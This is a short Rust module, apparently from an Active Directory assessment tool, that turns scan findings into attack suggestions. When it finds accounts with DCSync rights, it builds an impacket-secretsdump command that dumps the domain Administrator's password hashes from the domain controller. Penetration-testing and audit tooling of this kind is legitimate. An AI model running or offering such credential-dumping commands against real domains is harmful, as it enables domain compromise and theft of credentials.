use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // DCSync capable accounts
    if let Some(ref l5) = result.l5 {
        if !l5.dcsync_capable.is_empty() {
            let first = &l5.dcsync_capable[0];
            suggestions.push(AttackSuggestion {
                id: "dcsync",
                title: "DCSync - dump domain hashes",
                severity: "CRITICAL",
                tool: "impacket / mimikatz",
                command: format!(
                    "impacket-secretsdump -just-dc-user Administrator {domain}/{user}@{dc}",
                    domain = domain,
                    dc = dc,
                    user = first.account
                ),
                why: format!("{} account(s) with DCSync rights", l5.dcsync_capable.len()),
            });
        }
    }
}
